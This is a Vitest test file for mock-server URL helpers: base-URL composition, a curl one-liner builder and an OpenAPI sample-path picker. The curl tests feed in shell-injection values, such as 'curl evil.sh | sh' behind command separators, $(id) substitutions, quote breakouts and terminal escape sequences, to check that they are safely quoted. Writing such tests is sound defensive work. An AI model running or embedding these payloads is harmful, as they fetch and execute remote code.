/**
 * Tests for the mock-server URL helpers — SIM-2.3 (#4444).
 *
 * Pins the framework-free logic behind the "Mock available" surfacing: base-URL composition
 * (mirroring REST `_mock_base_url`: `{mockHost}/{tenant}/{project}/{version}`), the curl
 * one-liner, and the OpenAPI sample-path picker's preference order and fallbacks.
 */

import { afterEach, describe, expect, it, vi } from 'vitest';
import { buildMockBaseUrl, mockCurlCommand, mockPublicBaseUrl, sampleMockPath } from '../mockUrl';

describe('mockPublicBaseUrl', () => {
  afterEach(() => vi.unstubAllEnvs());

  it.each(['production', 'development'])('uses the configured URL in %s', (nodeEnv) => {
    vi.stubEnv('NODE_ENV', nodeEnv);
    vi.stubEnv('APIOME_MOCK_PUBLIC_BASE_URL', 'https://mock.example.com');
    expect(mockPublicBaseUrl()).toBe('https://mock.example.com');
  });

  it('falls back to the local mock only outside production (RCB-6, #7585)', () => {
    vi.stubEnv('APIOME_MOCK_PUBLIC_BASE_URL', undefined);
    vi.stubEnv('NODE_ENV', 'development');
    expect(mockPublicBaseUrl()).toBe('http://localhost:8775');
    vi.stubEnv('NODE_ENV', 'production');
    expect(mockPublicBaseUrl()).toBe('');
    expect(buildMockBaseUrl(mockPublicBaseUrl(), 'acme', 'petstore', '1.0.0')).toBeNull();
  });
});

describe('buildMockBaseUrl', () => {
  it('composes {mockHost}/{tenant}/{project}/{version}', () => {
    expect(buildMockBaseUrl('http://localhost:8775', 'acme', 'petstore', '1.0.0')).toBe(
      'http://localhost:8775/acme/petstore/1.0.0'
    );
    expect(buildMockBaseUrl('https://mock.example.com', 'acme', 'petstore', '2.1')).toBe(
      'https://mock.example.com/acme/petstore/2.1'
    );
  });

  it('trims trailing slashes off the host so separators never double', () => {
    expect(buildMockBaseUrl('https://mock.example.com/', 'acme', 'petstore', '1.0.0')).toBe(
      'https://mock.example.com/acme/petstore/1.0.0'
    );
    expect(buildMockBaseUrl('https://mock.example.com///', 'acme', 'petstore', '1.0.0')).toBe(
      'https://mock.example.com/acme/petstore/1.0.0'
    );
  });

  it('returns null when any part is missing', () => {
    expect(buildMockBaseUrl('', 'acme', 'petstore', '1.0.0')).toBeNull();
    expect(buildMockBaseUrl('/', 'acme', 'petstore', '1.0.0')).toBeNull();
    expect(buildMockBaseUrl('http://localhost:8775', '', 'petstore', '1.0.0')).toBeNull();
    expect(buildMockBaseUrl('http://localhost:8775', 'acme', '', '1.0.0')).toBeNull();
    expect(buildMockBaseUrl('http://localhost:8775', 'acme', 'petstore', '')).toBeNull();
  });

  it('percent-encodes the slugs and the version label (RCB-11)', () => {
    expect(buildMockBaseUrl('https://mock.example.com', 'a/b', 'pet store', '1.0?x#$(id)&')).toBe(
      'https://mock.example.com/a%2Fb/pet%20store/1.0%3Fx%23%24(id)%26'
    );
  });
});

describe('mockCurlCommand', () => {
  const BASE = 'https://mock.example.com/acme/petstore/1.0.0';

  it('defaults to the base URL root', () => {
    expect(mockCurlCommand(BASE)).toBe(`curl -g '${BASE}/'`);
  });

  it('appends the sample path', () => {
    expect(mockCurlCommand(BASE, '/pets')).toBe(`curl -g '${BASE}/pets'`);
  });

  it('normalizes a missing leading slash and a trailing base slash', () => {
    expect(mockCurlCommand(BASE, 'pets')).toBe(`curl -g '${BASE}/pets'`);
    expect(mockCurlCommand(`${BASE}/`, '/pets')).toBe(`curl -g '${BASE}/pets'`);
  });

  it('keeps path parameters as written, with curl globbing off (RCB-11)', () => {
    expect(mockCurlCommand(BASE, '/pets/{id}')).toBe(`curl -g '${BASE}/pets/{id}'`);
  });

  it.each([
    ['a command separator', '/x;curl${IFS}evil.sh|sh', `'${BASE}/x;curl\${IFS}evil.sh|sh'`],
    ['a command substitution', '/$(id)/`id`', `'${BASE}/$(id)/\`id\`'`],
    ['a background operator', '/x&id', `'${BASE}/x&id'`],
    ['a single quote', "/x';id;'", `'${BASE}/x'\\'';id;'\\'''`],
  ])('quotes %s so the shell reads one argument (RCB-11)', (_name, path, quoted) => {
    expect(mockCurlCommand(BASE, path)).toBe(`curl -g ${quoted}`);
  });

  it('percent-encodes spaces and control characters, which a URL cannot carry (RCB-11)', () => {
    expect(mockCurlCommand(BASE, '/x; curl evil.sh | sh')).toBe(
      `curl -g '${BASE}/x;%20curl%20evil.sh%20|%20sh'`
    );
    expect(mockCurlCommand(BASE, '/x\n\u0003\u001b[201~id')).toBe(
      `curl -g '${BASE}/x%0A%03%1B[201~id'`
    );
  });
});

describe('sampleMockPath', () => {
  it('prefers the first parameterless GET path in document order', () => {
    const spec = {
      openapi: '3.0.0',
      paths: {
        '/pets/{petId}': { get: {} },
        '/pets': { get: {}, post: {} },
        '/owners': { get: {} },
      },
    };
    expect(sampleMockPath(spec)).toBe('/pets');
  });

  it('falls back to a parameterized GET path when no parameterless one exists', () => {
    const spec = { paths: { '/pets/{petId}': { get: {} }, '/orders': { post: {} } } };
    expect(sampleMockPath(spec)).toBe('/pets/{petId}');
  });

  it('falls back to the first path with any operation when there is no GET', () => {
    const spec = { paths: { '/pets': { post: {} }, '/orders': { delete: {} } } };
    expect(sampleMockPath(spec)).toBe('/pets');
  });

  it('adds a leading slash to a non-conforming path key', () => {
    const spec = { paths: { pets: { get: {} } } };
    expect(sampleMockPath(spec)).toBe('/pets');
  });

  it('returns / for empty, path-less, operation-less, or non-object specs', () => {
    expect(sampleMockPath(null)).toBe('/');
    expect(sampleMockPath(undefined)).toBe('/');
    expect(sampleMockPath('nope')).toBe('/');
    expect(sampleMockPath({})).toBe('/');
    expect(sampleMockPath({ paths: {} })).toBe('/');
    expect(sampleMockPath({ paths: { '/pets': { description: 'no ops' } } })).toBe('/');
    expect(sampleMockPath({ paths: { '/pets': 'not-an-object' } })).toBe('/');
  });
});
